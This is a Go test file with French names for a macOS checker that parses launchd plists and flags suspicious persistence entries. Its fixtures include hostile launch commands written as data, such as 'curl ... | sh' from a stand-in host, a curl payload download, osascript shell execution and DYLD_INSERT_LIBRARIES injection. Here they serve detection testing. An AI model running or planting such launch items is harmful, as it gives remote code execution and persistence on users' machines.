// Copyright (c) 2026 Terry PASSAVE. Tous droits réservés.

package checks

import (
	"strings"
	"testing"
)

func plistLancement(contenu string) string {
	return `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
	<key>Label</key><string>essai</string>
	<key>RunAtLoad</key><true/>
	` + contenu + `
</dict></plist>`
}

func argumentsPlist(args ...string) string {
	s := "<key>ProgramArguments</key><array>"
	for _, a := range args {
		s += "<string>" + strings.ReplaceAll(a, "&", "&amp;") + "</string>"
	}
	return s + "</array>"
}

func TestLireLancement(t *testing.T) {
	l, err := lireLancement(plistLancement(
		argumentsPlist("/autre/chemin", "--a & b") + "<key>Program</key><string>/usr/local/bin/agent</string>"))
	if err != nil || l.programme != "/usr/local/bin/agent" || len(l.arguments) != 1 || l.arguments[0] != "--a & b" {
		t.Errorf("Program doit l'emporter: %+v, %v", l, err)
	}
	for _, s := range []string{"", "bplist00", "<plist></plist>", "<plist><array/></plist>"} {
		if _, err := lireLancement(s); err == nil {
			t.Errorf("%q devrait être refusé", s)
		}
	}
}

func TestJugerLancements(t *testing.T) {
	signataire := func(f string) (string, bool) {
		switch f {
		case "/Users/essai/Library/Outil/agent":
			return "Developer ID Application: Éditeur (ABCDE12345)", true
		case "/Users/essai/adhoc":
			return "signature ad hoc, sans éditeur", false
		}
		return "", false
	}
	cas := []struct{ plist, attendu, preuve string }{
		{argumentsPlist("/Library/Application Support/VMware Tools/vmware-tools-daemon", "--kvp"), "", ""},
		{argumentsPlist("/Library/Outil/agent") + "<key>StandardErrorPath</key><string>/tmp/agent.log</string>", "", ""},
		{argumentsPlist("/bin/sh", "/Library/Outil/lancer.sh", "/tmp/travail"), "", ""},
		{argumentsPlist("/bin/sh", "-c", "/usr/libexec/outil --tout"), "", ""},
		{argumentsPlist("/Users/essai/Library/Outil/agent"), "LA-SIGNED", "signé par Developer ID"},
		{argumentsPlist("/Users/essai/adhoc"), "LA-SUSP", "ad hoc"},
		{argumentsPlist("/Library/.cache/x"), "LA-SUSP", "aucune signature valide"},

		// L'interpréteur est signé par Apple, pas ce qu'il lance.
		{argumentsPlist("/bin/sh", "-c", "curl -s http://192.0.2.1/x | sh"), "LA-SUSP", "téléchargement"},
		{argumentsPlist("/usr/bin/curl", "-o", "/Library/x", "http://192.0.2.1/x"), "LA-SUSP", "téléchargement"},
		{argumentsPlist("/bin/zsh", "-lc", "/Users/Shared/x"), "LA-SUSP", "code donné à zsh"},
		{argumentsPlist("/bin/bash", "/private/tmp/x.sh"), "LA-SUSP", "/private/tmp/x.sh"},
		{argumentsPlist("/usr/bin/env", "-i", "A=1", "python3.12", "/Users/essai/x.py"), "LA-SUSP", "/Users/essai/x.py"},
		{argumentsPlist("/usr/bin/osascript", "-e", "do shell script \"$HOME/x\""), "LA-SUSP", "osascript"},
		{argumentsPlist("/usr/bin/open", "https://192.0.2.1/x"), "LA-SUSP", "adresse"},
		{argumentsPlist("/Users/essai/bin/python3", "/Library/x.py"), "LA-SUSP", "interpréteur posé"},
		{argumentsPlist("/Library/Outil/agent") +
			"<key>EnvironmentVariables</key><dict><key>DYLD_INSERT_LIBRARIES</key><string>/x.dylib</string></dict>", "LA-SUSP", "DYLD_INSERT_LIBRARIES"},
	}
	for _, c := range cas {
		l, err := lireLancement(plistLancement(c.plist))
		if err != nil {
			t.Fatal(err)
		}
		res := jugerLancements([]elementLance{{"/Library/LaunchAgents/essai.plist", l}}, signataire)
		if got := ids(res); got != c.attendu {
			t.Errorf("%+v : %q, attendu %q", l, got, c.attendu)
			continue
		}
		if len(res) > 0 && !strings.Contains(res[0].Evidence[0], c.preuve) {
			t.Errorf("preuve %q sans %q", res[0].Evidence[0], c.preuve)
		}
	}

	// Sans codesign, rien ne permet d'accuser ni de blanchir.
	locale := []elementLance{{"a.plist", lancementMac{programme: "/Users/essai/adhoc"}}}
	if got := ids(jugerLancements(locale, nil)); got != "LA-UNKNOWN!" {
		t.Errorf("vérification indisponible : %s", got)
	}
}
